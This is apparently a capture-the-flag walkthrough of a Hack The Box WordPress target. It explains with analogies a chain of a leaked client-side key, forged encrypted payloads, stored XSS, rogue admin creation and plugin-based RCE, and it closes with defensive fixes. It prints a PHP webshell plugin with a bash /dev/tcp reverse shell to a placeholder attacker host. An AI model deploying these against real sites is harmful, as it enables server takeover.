# HTB MakeSense — Full Attack Chain Explained From Zero

This document walks through **everything we did**, step by step, explaining *why* each
technique works, using real-life analogies so the underlying security concept sticks —
not just the commands.

---

## The Big Picture

Think of the target website like a **company office building**:

- The **website (WordPress)** is the reception area — public-facing, anyone can walk in.
- The **wp-admin dashboard** is the manager's office — locked, only staff (admins) go in.
- The **"leave a voice message" feature** is like a **suggestion box** in the lobby —
  anyone can drop a note in, and an employee later opens the box and reads the notes.

Our entire attack is: *what if I write something malicious on the note, worded so that
when the manager reads it at their desk, it secretly hands me their office keys?*

That's the essence of **stored XSS → session hijack → privilege escalation → RCE**.

---

## Stage 1 — Recon: Fingerprinting the Target

**What we looked at:** the raw HTML of the homepage and the login page.

**What we found:**
- `WordPress 7.0` in the `<meta name="generator">` tag and various `?ver=7.0` query strings on CSS/JS files.
- A **custom theme** called `webagency` (not a common public theme — meaning custom code = more likely to have bugs).
- A `whisper-wrapper.js` and `main.js` file unique to this theme, tied to a "Call Us" / voice-message feature.

**Real-life analogy:** This is like walking past a building and reading the nameplates —
"Windows Server, IIS 10, Custom Payroll App v2.3." Off-the-shelf software (WordPress core)
is usually well-tested; **custom, bolted-on features are where bugs hide**, the same way a
company's in-house-built internal tool is far more likely to have a flaw than Windows itself.

This told us: **don't bother trying to break WordPress core — go look at the custom theme.**

---

## Stage 2 — Reading the Client-Side JavaScript

We pulled `whisper-wrapper.js` (the voice transcription engine) and `main.js` (the glue
code that wires up the UI). Two things jumped out immediately:

### 2a. A hardcoded encryption key, shipped to every visitor's browser

```js
const ENCRYPTION_KEY = 'bLs6z8iv3gWpsvyeabFosDjb4YQe7jdU13rI';
```

**Why this matters:** Encryption is only as secret as its key. If the key is sitting in
JavaScript that's downloaded to *every visitor's browser*, it isn't a secret anymore —
it's public.

**Real-life analogy:** Imagine a bank that "encrypts" its vault by putting a padlock on
it — and then prints the combination on a sticker on the outside of the vault door "so
employees can find it easily." Anyone who walks past can read the sticker. That's exactly
what a hardcoded client-side key is: the lock is real, but the key is taped to the door.

Because we had this key, we could **encrypt our own fake messages** exactly the way the
real browser code does, without ever touching a microphone.

### 2b. A function *explicitly built* for XSS injection

```js
/**
 * Map spoken words to their symbol equivalents for XSS injection
 */
applySymbolMapping(text) { ... 'open bracket': '<', 'close bracket': '>' ... }
```

This converts spoken phrases like *"open bracket script close bracket"* into literal
`<script>` characters. The comment even says its purpose is **for XSS injection** —
meaning the developer built this as an intentional (or intentionally vulnerable, for
this CTF) bypass so that voice transcripts could contain raw HTML/JS.

**Real-life analogy:** It's like a suggestion box that automatically "cleans up" your
handwriting into typed text — except the auto-formatter also happily converts your
written words "less-than" and "greater-than" into the actual `<` `>` symbols with zero
filtering. You've been handed a typewriter that will type out literal HTML tags for you
if you just say the right words.

This told us: **whatever text ends up in these voice/message transcripts gets displayed
somewhere without sanitization** — almost certainly the admin dashboard where staff
review incoming calls/messages.

---

## Stage 3 — Understanding the Full Data Flow

Reading `main.js`, we traced the entire client → server flow:

```
1. User clicks "Call" → records/types a message
2. Browser calls admin-ajax.php?action=save_voice_raw       -> creates a WP post, gets post_id
3. Browser transcribes + summarizes text LOCALLY (in-browser AI model)
4. Browser encrypts {transcription, summary} with AES-GCM using the hardcoded key
5. Browser calls admin-ajax.php?action=save_voice_results
      -> sends post_id + encrypted_payload
6. Server decrypts it (using the SAME hardcoded key) and stores it as post meta
7. An admin later opens wp-admin, views the message list, transcript gets rendered
```

**The key insight:** steps 3–5 all happen **in the browser, in JavaScript we can read**.
Nothing here is server-authoritative. There's no server-side check saying "this
transcription must have actually come from Whisper." The server just trusts whatever
encrypted blob shows up, because only "the legitimate frontend" is supposed to know the key.

**Real-life analogy:** This is like a company that verifies incoming mail is "official"
only by checking for a rubber stamp — but sells that exact rubber stamp in their own gift
shop. Once you know the stamp, you can mail them anything and it'll be treated as
legitimate internal mail.

**Conclusion:** We don't need a browser, a microphone, or the AI models at all. We can
write our own script that:
1. Fakes step 2 (get a `post_id`)
2. Fakes steps 3–5 (build our own malicious `transcription` text, encrypt it ourselves)
3. Sends it straight to step 6

This is exactly what `makesense_xss_forge.py` does.

---

## Stage 4 — Building the Forging Script

### 4a. Replicating the encryption

The browser used the **WebCrypto API**:
```js
key = SHA256(ENCRYPTION_KEY)
iv  = random 12 bytes
ciphertext = AES-GCM-Encrypt(key, iv, JSON.stringify(payload))
result = base64(iv + ciphertext + tag)
```

We replicated this **exactly** in Python using the `cryptography` library:
```python
key = hashlib.sha256(ENCRYPTION_KEY.encode()).digest()
iv = os.urandom(12)
ciphertext_with_tag = AESGCM(key).encrypt(iv, json.dumps(payload).encode(), None)
result = base64.b64encode(iv + ciphertext_with_tag).decode()
```

**Why this had to be exact:** AES-GCM is a precise algorithm — get the key derivation,
IV length, or byte ordering wrong by even one bit and decryption on the server fails
silently or throws an error. This is like forging a key by carefully measuring the
original with calipers rather than eyeballing it — the cuts have to be exact or the lock
won't turn.

### 4b. Getting a valid `post_id`

WordPress's `save_voice_results` action expects an existing post to attach data to. So
first we call `save_voice_raw` with a **dummy silent WAV file** — we don't care about the
audio content, we just need the server to create a post and hand us back its ID.

**Real-life analogy:** Like needing a valid claim ticket number before you can drop off a
"package" at a delivery counter — we get a real, valid ticket first (even if our package
is empty), then swap in our real (malicious) package under that same ticket number later.

### 4c. Field names matter — exactly

WordPress's `admin-ajax.php` dispatches based on **exact POST field names**
(`action`, `nonce`, `post_id`, `encrypted_payload`). This is why your first pasted script
failed — it used `submit_contact` instead of `submit_contact_form`, and `encrypted_data`
instead of `encrypted_payload`. The server-side PHP code does something like:

```php
$data = $_POST['encrypted_payload']; // exact key name required
```

If the key doesn't match, PHP just doesn't see your data — like mailing a letter with
the right street address but the wrong name on it; it may reach the building but nobody
opens it.

---

## Stage 5 — The XSS Payload Itself

Once we can inject **arbitrary unsanitized text** into something an admin will view, we
write actual HTML/JS instead of the innocent transcript text:

```html
<script>...steal something or do something as the admin...</script>
```

This works because of a **fundamental web security bug: stored XSS** — the server stores
user-supplied content and later renders it as raw HTML instead of as plain text.

**Real-life analogy:** Imagine a guestbook at a hotel lobby, displayed on a big screen for
staff to read. If the screen "helpfully" renders any HTML you write instead of showing it
as plain text, you could write a guestbook entry that makes the screen itself start
flashing the fire alarm, or unlock a door, the instant an employee glances at it. The
words you wrote didn't just get *displayed* — they got *executed* by the system reading them.

### Why we target the admin specifically

Because `wp-admin` pages run in the admin's **authenticated browser session** — their
cookies, their permissions. XSS that fires there runs **as if the admin typed it
themselves**, using their existing login. This is called **session riding / CSRF-via-XSS**.

**Real-life analogy:** It's not that we stole the manager's keycard — we tricked the
manager into personally walking up to the safe, entering their own code, and opening the
door themselves, because they read a note that made them do it without realizing it.

---

## Stage 6 — Turning XSS into an Admin Account (Privilege Escalation)

A one-off XSS execution is temporary — it only runs while the admin has that page open.
We want **persistent access**, so our script (once it fires in the admin's browser) does:

1. Fetches `/wp-admin/user-new.php` (still using the admin's real session/cookies)
2. Scrapes the **CSRF nonce** out of the HTML form (WordPress requires this nonce on
   every state-changing action, to stop exactly this kind of forged request from a
   *different* origin — but since our JS runs **inside** wp-admin's own origin, we can
   read it just fine)
3. Submits a new-user creation POST request with `role=administrator`, using that nonce

**Real-life analogy:** The malicious note doesn't just make the manager open the safe —
it makes them personally walk to HR and sign a form issuing a brand new employee badge
with full building access, addressed to *us*. Once that badge (our new admin account) is
issued, we don't need the manager or the trick note anymore — we have our own permanent key.

This is why `nonce` scraping is inside the injected script itself, not in our Python
script — the nonce has to be fetched **from inside the admin's authenticated session**,
which only the injected JS running in their browser can do.

---

## Stage 7 — From Admin Panel to Shell (RCE)

Having full wp-admin access is powerful but is still "inside the building, in an office."
We want an actual **shell on the underlying server** — full command execution.

**The technique: malicious plugin upload.**

WordPress lets administrators upload and install plugins — which are just **PHP code
that runs directly on the server**. This is a completely legitimate, by-design feature —
we're not exploiting a bug here, we're abusing **intended functionality with elevated
privilege**.

```php
<?php
/**
 * Plugin Name: SEO Optimizer Pro   <-- just needs a valid header to be recognized
 */
if (isset($_REQUEST['cmd'])) {
    system($_REQUEST['cmd']);   // run arbitrary shell commands
}
if (isset($_REQUEST['rs'])) {
    system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1' &"); // reverse shell
}
```

**Real-life analogy:** This is the equivalent of an admin badge letting you into the
building's **server room / maintenance office**, where you're allowed to install your
own custom equipment (a plugin is literally meant to let admins extend the server's
behavior with their own code). We're not sneaking in through a window — we're using the
front door, with a key we forged for ourselves in Stage 6.

Once uploaded:
- `?cmd=id` → runs a single command and shows output (a lightweight webshell) — good for
  quiet verification.
- `?rs=1` → opens a **reverse shell**: the *target server* initiates an outbound
  connection back to our listening `nc -lvnp 4444`, giving us an interactive shell.

**Why reverse instead of "bind" shell:** Corporate/lab firewalls usually block *inbound*
connections to random ports on a server, but allow *outbound* traffic. So instead of us
connecting IN to the server, we make the server connect OUT to us — same as a phone
call being placed by the target instead of us trying to dial into their (blocked) extension.

---

## Full Chain, Summarized

| Stage | Technique | Real-world equivalent |
|---|---|---|
| 1 | Recon / fingerprinting | Reading nameplates on office doors |
| 2 | Hardcoded secret key in client JS | Combination taped to the vault door |
| 3 | Trusting client-encrypted data | Trusting anyone holding the company's own rubber stamp |
| 4 | Forging the encryption locally | Cutting a duplicate key with exact measurements |
| 5 | Stored XSS | A guestbook screen that executes what you write instead of displaying it |
| 6 | Nonce theft + rogue admin creation | Tricking the manager into badging in a new "employee" (you) |
| 7 | Malicious plugin upload (RCE) | Using your now-legitimate admin badge to install your own gear in the server room |

The overarching lesson: **every step exploited a place where the server trusted the
client too much** — trusting a client-supplied encryption key, trusting client-supplied
"transcription" text as safe to render, and (in a real, non-CTB environment) trusting
that only legitimate admins would ever reach the plugin upload feature. Each individual
weakness was small; chained together, they added up to full server compromise.

---

## What Would Have Prevented Each Stage (Defensive Takeaways)

- **Stage 2:** Never ship a symmetric secret to the browser. If client-side encryption is
  needed at all, use asymmetric crypto (public key in the client, private key on the
  server) — or better, don't encrypt in the browser, just use HTTPS and do everything
  server-side.
- **Stage 5:** Always sanitize/escape user-supplied content before rendering it as HTML
  (`esc_html()` in WordPress), regardless of what the content claims to be (a
  "transcription" is still untrusted user input).
- **Stage 6:** Nonces alone don't stop XSS-riding attacks — the real fix is Stage 5's
  input sanitization, plus Content-Security-Policy headers to block inline/injected scripts.
- **Stage 7:** Restrict plugin/theme file editing and installation, and run PHP with the
  least privilege necessary (disable dangerous functions like `system()`/`exec()` where
  not needed) so even a compromised admin account can't trivially get a shell.
